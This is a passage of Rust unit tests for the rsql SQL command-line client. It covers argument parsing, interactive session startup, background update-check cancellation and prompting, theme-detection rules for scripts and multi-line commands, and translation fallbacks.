            ..Default::default()
        };
        assert_eq!(run(profile_args, &sources)?, 0);

        let command_args = Args {
            shell_args: ShellArgs {
                url: "rusqlite://".to_string(),
                commands: vec!["SELECT 1".to_string()],
                ..Default::default()
            },
            disable_update_check: true,
            ..Default::default()
        };
        assert_eq!(run(command_args, &sources)?, 0);
        Ok(())
    }

    #[tokio::test]
    async fn test_start_interactive_session() -> Result<()> {
        let configuration = Configuration {
            program_name: "rsql".to_string(),
            version: "0.0.0".to_string(),
            locale: "en".to_string(),
            color: false,
            command_identifier: ".".to_string(),
            config_dir: None,
            ..Default::default()
        };
        let full_version = version::full(&configuration);

        let mut out = Vec::new();
        let disabled_args = Args {
            disable_update_check: true,
            ..Default::default()
        };
        assert!(
            start_interactive_session(
                &disabled_args,
                &configuration,
                &full_version,
                true,
                &mut out,
            )?
            .is_none()
        );
        assert!(String::from_utf8(out)?.contains(".help"));

        // Non-terminal stdin skips starting update check
        let mut out = Vec::new();
        let enabled_args = Args::default();
        assert!(
            start_interactive_session(
                &enabled_args,
                &configuration,
                &full_version,
                false,
                &mut out,
            )?
            .is_none()
        );

        // Missing config_dir returns None from BackgroundUpdateCheck::start
        let mut out = Vec::new();
        assert!(
            start_interactive_session(
                &enabled_args,
                &configuration,
                &full_version,
                true,
                &mut out,
            )?
            .is_none()
        );

        // With a configured dir, start_interactive_session spawns BackgroundUpdateCheck
        let temp_dir = tempfile::tempdir()?;
        let with_dir_config = Configuration {
            config_dir: Some(temp_dir.path().to_path_buf()),
            ..configuration.clone()
        };
        let mut out = Vec::new();
        let started = start_interactive_session(
            &enabled_args,
            &with_dir_config,
            &full_version,
            true,
            &mut out,
        )?;
        assert!(started.is_some());
        drop(started);

        // Interactive execute with invalid URL exercises start_interactive_session in execute
        let interactive_err = execute(
            Args {
                shell_args: ShellArgs {
                    url: "nonexistent-driver://".to_string(),
                    ..Default::default()
                },
                disable_update_check: true,
                ..Default::default()
            },
            configuration,
            Output::default(),
        )
        .await;
        assert!(interactive_err.is_err());
        Ok(())
    }

    async fn noop_apply((): ()) -> Result<()> {
        Ok(())
    }

    async fn finish_with_prompt_spy<T>(
        check: BackgroundUpdateCheck<T>,
        can_prompt: bool,
    ) -> Option<T> {
        let mut received = None;
        finish_update_check_with(Some(check), can_prompt, |updater| {
            received = Some(updater);
            async { Ok(()) }
        })
        .await;
        received
    }

    fn start_with_task_spy(
        precheck: impl FnOnce() -> Result<bool> + Send + 'static,
    ) -> (
        BackgroundUpdateCheck<u32>,
        Arc<AtomicBool>,
        mpsc::Receiver<()>,
    ) {
        let task_called = Arc::new(AtomicBool::new(false));
        let task_called_clone = Arc::clone(&task_called);
        let (exited_tx, exited_rx) = mpsc::channel::<()>();
        let check = BackgroundUpdateCheck::<u32>::start_with(precheck, move || async move {
            task_called_clone.store(true, Ordering::Release);
            drop(exited_tx);
            Ok(Some(1))
        })
        .expect("background check should spawn");
        (check, task_called, exited_rx)
    }

    fn wait_for_ready<T>(check: &BackgroundUpdateCheck<T>) -> Result<Option<T>> {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(2);
        loop {
            if let Some(res) = check.try_take_ready() {
                return res;
            }
            assert!(
                std::time::Instant::now() < deadline,
                "timed out waiting for background update check result"
            );
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
    }

    #[tokio::test]
    async fn test_finish_update_check_branches() {
        let ready_check = |result: Result<Option<()>>| {
            let (tx, rx) = mpsc::channel();
            tx.send(result).expect("channel open");
            BackgroundUpdateCheck {
                result_rx: rx,
                cancelled: Arc::new(AtomicBool::new(false)),
                cancel: Arc::new(Notify::new()),
            }
        };

        // Only exercise the real prompt when stdin cannot block on an interactive response.
        let (tx, rx) = mpsc::channel();
        tx.send(Ok(Some(axoupdater::AxoUpdater::new_for("rsql_cli"))))
            .expect("channel open");
        let updater_check = BackgroundUpdateCheck {
            result_rx: rx,
            cancelled: Arc::new(AtomicBool::new(false)),
            cancel: Arc::new(Notify::new()),
        };
        finish_update_check(
            Some(updater_check),
            &Configuration::default(),
            !io::stdin().is_terminal(),
        )
        .await;

        // finish_update_check_with branches
        finish_update_check_with::<(), _, _>(None, true, noop_apply).await;

        let (_tx_pending, rx_pending) = mpsc::channel::<Result<Option<()>>>();
        let pending_check = BackgroundUpdateCheck {
            result_rx: rx_pending,
            cancelled: Arc::new(AtomicBool::new(false)),
            cancel: Arc::new(Notify::new()),
        };
        finish_update_check_with(Some(pending_check), true, noop_apply).await;

        finish_update_check_with(Some(ready_check(Ok(Some(())))), true, noop_apply).await;

        assert_eq!(
            finish_with_prompt_spy(ready_check(Ok(Some(()))), true).await,
            Some(())
        );

        finish_update_check_with(Some(ready_check(Ok(Some(())))), true, |()| async {
            Err(Error::Message("apply failed".to_string()))
        })
        .await;

        finish_update_check_with(Some(ready_check(Ok(None))), true, noop_apply).await;

        finish_update_check_with(
            Some(ready_check(Err(Error::Message("check failed".to_string())))),
            true,
            noop_apply,
        )
        .await;

        // Disconnected sender (e.g. panicked background thread) is handled cleanly.
        let (tx_disconnected, rx_disconnected) = mpsc::channel::<Result<Option<()>>>();
        drop(tx_disconnected);
        let disconnected_check = BackgroundUpdateCheck {
            result_rx: rx_disconnected,
            cancelled: Arc::new(AtomicBool::new(false)),
            cancel: Arc::new(Notify::new()),
        };
        finish_update_check_with(Some(disconnected_check), true, noop_apply).await;
    }

    #[test]
    fn test_profile_keeps_theme_detection_disabled() -> Result<()> {
        let mut parsed = Args::try_parse_from(["rsql", "--agent", "no", "profile", "list"])?;
        assert!(parsed.command.is_some());

        // Even before `args.command.take()`, `profile` disables theme detection.
        let prepared_with_cmd = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &parsed,
            None,
            None,
            true,
        )?;
        assert!(!prepared_with_cmd.builder.detect_theme());

        // Matches `run()` after `args.command.take()` with `.with_theme_detection(false)`.
        let _command = parsed.command.take();
        let prepared_after_take = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0").with_theme_detection(false),
            &parsed,
            None,
            None,
            true,
        )?;
        assert!(!prepared_after_take.builder.detect_theme());
        Ok(())
    }

    #[test]
    fn test_theme_detection_for_file_scripts_and_multiline_commands() -> Result<()> {
        let mut script = tempfile::NamedTempFile::new()?;
        writeln!(script, ".format json\nSELECT 1;")?;
        let script_path = script.path().to_string_lossy().to_string();

        // `-f script.sql` with default format and dot-commands enabled requires theme detection.
        let file_args = Args::try_parse_from(["rsql", "--agent", "no", "-f", &script_path])?;
        let prepared_file = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &file_args,
            None,
            None,
            true,
        )?;
        assert!(prepared_file.builder.detect_theme());

        // `-f script.sql --sql-only` with default `psql` format skips theme detection.
        let file_sql_only = Args::try_parse_from([
            "rsql",
            "--agent",
            "no",
            "--sql-only",
            "true",
            "-f",
            &script_path,
        ])?;
        let prepared_file_sql_only = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &file_sql_only,
            None,
            None,
            true,
        )?;
        assert!(!prepared_file_sql_only.builder.detect_theme());

        // `-f script.sql --sql-only` with a highlighted format still runs theme detection.
        let file_sql_only_json = Args::try_parse_from([
            "rsql",
            "--agent",
            "no",
            "--sql-only",
            "true",
            "--format",
            "json",
            "-f",
            &script_path,
        ])?;
        let prepared_file_json = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &file_sql_only_json,
            None,
            None,
            true,
        )?;
        assert!(prepared_file_json.builder.detect_theme());

        // Multi-line `--` argument with a dot-command on a later line requires theme detection.
        let multiline_args = Args::try_parse_from([
            "rsql",
            "--agent",
            "no",
            "--",
            "SELECT 1;\n  .format json\nSELECT 2;",
        ])?;
        let prepared_multiline = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &multiline_args,
            None,
            None,
            true,
        )?;
        assert!(prepared_multiline.builder.detect_theme());

        // Custom command identifier on a later line requires theme detection.
        let custom_id_args =
            Args::try_parse_from(["rsql", "--agent", "no", "--", "SELECT 1;\n\\schema"])?;
        let prepared_custom_id = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0").with_command_identifier("\\"),
            &custom_id_args,
            None,
            None,
            true,
        )?;
        assert!(prepared_custom_id.builder.detect_theme());

        // Multi-line `--` argument with `--sql-only` disables dot-commands and skips detection.
        let multiline_sql_only = Args::try_parse_from([
            "rsql",
            "--agent",
            "no",
            "--sql-only",
            "true",
            "--",
            "SELECT 1;\n.format json\nSELECT 2;",
        ])?;
        let prepared_multiline_sql_only = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &multiline_sql_only,
            None,
            None,
            true,
        )?;
        assert!(!prepared_multiline_sql_only.builder.detect_theme());

        // Plain non-interactive SQL skips theme detection.
        let plain_sql_args = Args::try_parse_from(["rsql", "--agent", "no", "--", "SELECT 1"])?;
        let prepared_plain_sql = prepare_configuration_builder(
            ConfigurationBuilder::new("rsql", "0.0.0"),
            &plain_sql_args,
            None,
            None,
            true,
        )?;
        assert!(!prepared_plain_sql.builder.detect_theme());

        Ok(())
    }

    #[test]
    fn test_background_update_check_suppresses_progress_including_spawned_tasks() {
        let (done_tx, done_rx) = mpsc::sync_channel(1);
        let check = BackgroundUpdateCheck::start_with(
            || Ok(true),
            move || async move {
                let direct_suppressed = rsql_core::is_progress_suppressed();
                let spawned_suppressed = tokio::spawn(async {
                    let _span = tracing::debug_span!(parent: None, "Connection").entered();
                    rsql_core::is_progress_suppressed()
                })
                .await
                .expect("spawned task must not panic");
                done_tx
                    .send((direct_suppressed, spawned_suppressed))
                    .expect("receiver must be alive");
                Ok(Some(42u32))
            },
        )
        .expect("background update check should spawn");

        let (direct_suppressed, spawned_suppressed) = done_rx
            .recv_timeout(std::time::Duration::from_secs(2))
            .expect("background update check should complete");
        assert!(direct_suppressed);
        assert!(spawned_suppressed);
        assert!(!rsql_core::is_progress_suppressed());

        let ready = wait_for_ready(&check);
        assert_eq!(ready.unwrap(), Some(42u32));
    }

    #[tokio::test]
    async fn test_background_update_check_cancels_and_does_not_block_on_blocking_lookup() {
        struct NotifyOnDrop(mpsc::SyncSender<()>);
        impl Drop for NotifyOnDrop {
            fn drop(&mut self) {
                let _sent = self.0.send(());
            }
        }

        let (started_tx, started_rx) = mpsc::sync_channel(1);
        let (cancelled_tx, cancelled_rx) = mpsc::sync_channel(1);
        let (release_tx, release_rx) = mpsc::sync_channel::<()>(1);

        let check = BackgroundUpdateCheck::<axoupdater::AxoUpdater>::start_with(
            || Ok(true),
            move || async move {
                let _drop_signal = NotifyOnDrop(cancelled_tx);
                let _blocking = tokio::task::spawn_blocking(move || {
                    let _sent = started_tx.send(());
                    let _released = release_rx.recv_timeout(std::time::Duration::from_secs(30));
                });
                std::future::pending::<Result<Option<axoupdater::AxoUpdater>>>().await
            },
        )
        .expect("background update check should spawn");

        started_rx
            .recv_timeout(std::time::Duration::from_secs(2))
            .expect("blocking task should start");

        let start = std::time::Instant::now();
        finish_update_check(Some(check), &Configuration::default(), true).await;
        assert!(
            start.elapsed() < std::time::Duration::from_secs(2),
            "unfinished update check must not delay exit"
        );
        cancelled_rx
            .recv_timeout(std::time::Duration::from_secs(2))
            .expect("dropping BackgroundUpdateCheck must cancel the in-flight async task");
        // Release the simulated stalled DNS lookup thread once exit non-blocking is verified.
        drop(release_tx);
    }

    #[tokio::test]
    async fn test_finish_update_check_skips_prompt_when_cannot_prompt() {
        struct NotifyOnDrop(mpsc::SyncSender<()>);
        impl Drop for NotifyOnDrop {
            fn drop(&mut self) {
                let _sent = self.0.send(());
            }
        }

        let ready_check = |value: u32| {
            let (tx, rx) = mpsc::channel();
            tx.send(Ok(Some(value))).expect("channel open");
            BackgroundUpdateCheck {
                result_rx: rx,
                cancelled: Arc::new(AtomicBool::new(false)),
                cancel: Arc::new(Notify::new()),
            }
        };

        // Even when an update is already available, prompting is skipped when `can_prompt` is false.
        assert_eq!(
            finish_with_prompt_spy(ready_check(7), false).await,
            None,
            "must not prompt when stdin is not a terminal or REPL exited on readline error"
        );

        // When prompting is permitted and an update is ready, the prompt runs with the updater.
        assert_eq!(finish_with_prompt_spy(ready_check(9), true).await, Some(9));

        // When `can_prompt` is false and a check is still in flight, it is cancelled immediately.
        let (started_tx, started_rx) = mpsc::sync_channel(1);
        let (cancelled_tx, cancelled_rx) = mpsc::sync_channel(1);
        let pending_check = BackgroundUpdateCheck::<u32>::start_with(
            || Ok(true),
            move || async move {
                let _drop_signal = NotifyOnDrop(cancelled_tx);
                let _sent = started_tx.send(());
                std::future::pending::<Result<Option<u32>>>().await
            },
        )
        .expect("background check should spawn");
        started_rx
            .recv_timeout(std::time::Duration::from_secs(2))
            .expect("pending check should start");
        assert_eq!(finish_with_prompt_spy(pending_check, false).await, None);
        cancelled_rx
            .recv_timeout(std::time::Duration::from_secs(2))
            .expect("skipping prompt must still cancel an in-flight background check");
    }

    #[test]
    fn test_background_update_check_skips_when_not_due_or_missing_config_dir() {
        assert!(
            BackgroundUpdateCheck::start(Configuration {
                config_dir: None,
                ..Default::default()
            })
            .is_none()
        );

        // Recent `last_update_check` timestamp causes `BackgroundUpdateCheck::start` to skip cleanly.
        let temp_dir = tempfile::tempdir().expect("tempdir");
        let recent = chrono::Utc::now().to_rfc3339();
        fs::write(temp_dir.path().join("last_update_check"), recent).expect("write timestamp");
        let started_recent = BackgroundUpdateCheck::start(Configuration {
            config_dir: Some(temp_dir.path().to_path_buf()),
            ..Default::default()
        })
        .expect("background check should spawn");
        assert!(wait_for_ready(&started_recent).unwrap().is_none());

        // Precheck error propagates cleanly without running the update task.
        let (error_check, error_task_called, error_exited_rx) =
            start_with_task_spy(|| Err(Error::Message("precheck failed".to_string())));
        assert!(wait_for_ready(&error_check).is_err());
        assert_eq!(
            error_exited_rx.recv_timeout(std::time::Duration::from_secs(2)),
            Err(mpsc::RecvTimeoutError::Disconnected)
        );
        assert!(!error_task_called.load(Ordering::Acquire));

        // Precheck returning Ok(false) skips the update task.
        let (not_due_check, not_due_task_called, not_due_exited_rx) =
            start_with_task_spy(|| Ok(false));
        assert_eq!(wait_for_ready(&not_due_check).unwrap(), None);
        assert_eq!(
            not_due_exited_rx.recv_timeout(std::time::Duration::from_secs(2)),
            Err(mpsc::RecvTimeoutError::Disconnected)
        );
        assert!(!not_due_task_called.load(Ordering::Acquire));

        // Dropping while precheck is in flight cancels before starting the async runtime.
        let (precheck_started_tx, precheck_started_rx) = mpsc::sync_channel(1);
        let (precheck_release_tx, precheck_release_rx) = mpsc::sync_channel::<()>(1);
        let (cancelled_during_precheck, cancelled_task_called, cancelled_exited_rx) =
            start_with_task_spy(move || {
                let _sent = precheck_started_tx.send(());
                let _released = precheck_release_rx.recv_timeout(std::time::Duration::from_secs(2));
                Ok(true)
            });
        precheck_started_rx
            .recv_timeout(std::time::Duration::from_secs(2))
            .expect("precheck should start");
        drop(cancelled_during_precheck);
        drop(precheck_release_tx);
        assert_eq!(
            cancelled_exited_rx.recv_timeout(std::time::Duration::from_secs(2)),
            Err(mpsc::RecvTimeoutError::Disconnected),
            "background thread should exit promptly after post-precheck cancellation"
        );
        assert!(!cancelled_task_called.load(Ordering::Acquire));

        // Precheck returning Ok(true) executes the update task and returns its result.
        let (due_check, due_task_called, due_exited_rx) = start_with_task_spy(|| Ok(true));
        assert_eq!(wait_for_ready(&due_check).unwrap(), Some(1));
        assert_eq!(
            due_exited_rx.recv_timeout(std::time::Duration::from_secs(2)),
            Err(mpsc::RecvTimeoutError::Disconnected)
        );
        assert!(due_task_called.load(Ordering::Acquire));
    }

    #[test]
    fn update_check_handles_startup_failures_and_early_cancellation() {
        let (_, result_rx) = mpsc::channel();
        let check = BackgroundUpdateCheck::<()> {
            result_rx,
            cancelled: Arc::new(AtomicBool::new(false)),
            cancel: Arc::new(Notify::new()),
        };
        let cancelled = Arc::clone(&check.cancelled);
        let cancel = Arc::clone(&check.cancel);
        assert!(
            check
                .started(Err(io::Error::other("thread unavailable")))
                .is_none()
        );
        assert!(cancelled.load(Ordering::Acquire));

        let prechecks = std::cell::Cell::new(0);
        let precheck = || {
            prechecks.set(prechecks.get() + 1);
            Ok(true)
        };
        let calls = std::cell::Cell::new(0);
        let task = || {
            calls.set(calls.get() + 1);
            std::future::ready(Ok(Some(())))
        };
        let stopped = BackgroundUpdateCheck::<()>::run_worker(&cancelled, &cancel, precheck, task);
        assert!(stopped.is_none());
        assert_eq!(prechecks.get(), 0);
        let runtime = tokio::runtime::Builder::new_current_thread().build();
        let result = BackgroundUpdateCheck::<()>::run_task(runtime, &cancelled, &cancel, task);
        assert!(result.is_none());

        let active = AtomicBool::new(false);
        let failed = BackgroundUpdateCheck::<()>::run_task(
            Err(io::Error::other("runtime unavailable")),
            &active,
            &Notify::new(),
            task,
        );
        let error = failed
            .expect("reported startup failure")
            .expect_err("runtime failed");
        assert!(error.to_string().contains("runtime unavailable"));
        assert_eq!(calls.get(), 0);
        let ready =
            BackgroundUpdateCheck::<()>::run_worker(&active, &Notify::new(), precheck, task);
        assert_eq!(prechecks.get(), 1);
        assert!(matches!(ready, Some(Ok(Some(())))));
        assert_eq!(calls.get(), 1);
    }
}

#[cfg(test)]
#[test]
fn translations_support_namespaced_extensions_and_fallbacks() {
    static EXTENSION: std::sync::LazyLock<rust_i18n::SimpleBackend> =
        std::sync::LazyLock::new(|| {
            let mut backend = rust_i18n::SimpleBackend::new();
            backend.add_translations(
                "en".into(),
                std::collections::HashMap::from([("extra.test_message".into(), "Example".into())]),
            );
            backend
        });
    _rust_i18n_extend(&*EXTENSION, "extra");
    assert_eq!(_rust_i18n_translate("en-US", "test_message"), "Example");
    assert_eq!(_rust_i18n_translate("xx", "test_message"), "Example");
    assert!(_rust_i18n_try_translate("en", "banner_version").is_some());
    assert_eq!(_rust_i18n_translate("xx", "unknown_key"), "xx.unknown_key");
    assert!(
        _rust_i18n_available_locales()
            .iter()
            .any(|locale| locale == "en")
    );
}
